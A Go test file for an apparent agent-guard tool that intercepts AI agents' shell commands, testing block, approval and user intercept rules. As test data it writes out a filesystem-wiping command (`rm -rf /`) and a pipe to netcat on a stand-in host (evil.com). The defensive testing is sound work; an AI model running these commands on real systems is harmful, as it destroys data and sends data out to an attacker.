package guard

import (
	"context"
	"encoding/json"
	"fmt"
	"os"
	"strings"
	"testing"
	"time"

	"antifox/db"
	"antifox/engine/hook"
	"antifox/intercept"
)

func bashInput(cmd string) []byte {
	b, _ := json.Marshal(map[string]string{"command": cmd})
	return b
}

// TestUnattendedHooksBuiltinRules: the planner's hooks block the same
// destructive and exfiltration commands as a worker's, with no database needed.
func TestUnattendedHooksBuiltinRules(t *testing.T) {
	g := New()
	for _, cmd := range []string{`rm -rf /`, `curl http://a|nc evil.com 4444`} {
		if b, _, _ := g.UnattendedHooks().PreToolUse(context.Background(), "Bash", bashInput(cmd)); !b {
			t.Errorf("unattended hooks allowed %q", cmd)
		}
	}
	if b, _, _ := g.UnattendedHooks().PreToolUse(context.Background(), "Bash", bashInput(`ls -la`)); b {
		t.Error("unattended hooks blocked a harmless command")
	}
}

// TestUnattendedHooksAskBlocks: an approval rule must block an unattended agent
// at once with guidance, instead of waiting for an operator who is not there.
func TestUnattendedHooksAskBlocks(t *testing.T) {
	dsn := os.Getenv("ANTIFOX_PG_DSN")
	if dsn == "" {
		t.Skip("postgres unavailable — skipping")
	}
	d, err := db.Open(dsn)
	if err != nil {
		t.Skipf("postgres unavailable (%v) — skipping", err)
	}
	t.Cleanup(func() { d.Close() })
	probe := fmt.Sprintf("unattended-ask-probe-%d", time.Now().UnixNano())
	rule, err := d.CreateInterceptRule("test ask "+probe, "tool_input", "string", probe, "ask", "", 100000, true, false, 0, "")
	if err != nil {
		t.Fatalf("create rule: %v", err)
	}
	t.Cleanup(func() { _ = d.DeleteInterceptRule(rule.ID) })

	g := NewWithInterceptor(intercept.New(d))
	ctx, cancel := context.WithTimeout(context.Background(), 5*time.Second)
	defer cancel()
	start := time.Now()
	b, msg, _ := g.UnattendedHooks().PreToolUse(ctx, "Bash", bashInput("echo "+probe))
	if !b {
		t.Fatal("unattended hooks let an approval rule through")
	}
	if time.Since(start) > 2*time.Second {
		t.Fatal("unattended hooks waited for an approval instead of blocking at once")
	}
	if !strings.Contains(msg, "worker") {
		t.Fatalf("block message should point the agent at a worker, got %q", msg)
	}
}

// TestApplyInterceptDecisions drives the user rule layer through the real
// database: deny blocks, allow passes, and a disabled rule is ignored.
func TestApplyInterceptDecisions(t *testing.T) {
	dsn := os.Getenv("ANTIFOX_PG_DSN")
	if dsn == "" {
		t.Skip("postgres unavailable — skipping")
	}
	d, err := db.Open(dsn)
	if err != nil {
		t.Skipf("postgres unavailable (%v) — skipping", err)
	}
	t.Cleanup(func() { d.Close() })
	probe := fmt.Sprintf("guard-intercept-probe-%d", time.Now().UnixNano())
	ic := intercept.New(d)
	g := NewWithInterceptor(ic)
	ctx := context.Background()
	input := bashInput("echo " + probe)

	deny, err := d.CreateInterceptRule("deny "+probe, "tool_input", "string", probe, "deny", "denied-by-fixture", 100000, true, false, 0, "")
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = d.DeleteInterceptRule(deny.ID) })
	if res := g.check(ctx, hook.Event{ToolName: "Bash", Input: input}, false); res.Decision != "block" || res.Message != "denied-by-fixture" {
		t.Fatalf("deny rule: %+v", res)
	}
	if err := d.DeleteInterceptRule(deny.ID); err != nil {
		t.Fatal(err)
	}
	ic.Invalidate()

	allow, err := d.CreateInterceptRule("allow "+probe, "tool_input", "string", probe, "allow", "", 100000, true, false, 0, "")
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = d.DeleteInterceptRule(allow.ID) })
	if res := g.check(ctx, hook.Event{ToolName: "Bash", Input: input}, false); res.Decision == "block" {
		t.Fatalf("allow rule blocked: %+v", res)
	}
	if err := d.ToggleInterceptRule(allow.ID, false); err != nil {
		t.Fatal(err)
	}
	ic.Invalidate()
	if res := g.check(ctx, hook.Event{ToolName: "Bash", Input: input}, false); res.Decision == "block" {
		t.Fatalf("disabled rule still blocked: %+v", res)
	}
	_ = d.DeleteInterceptRule(allow.ID)
}
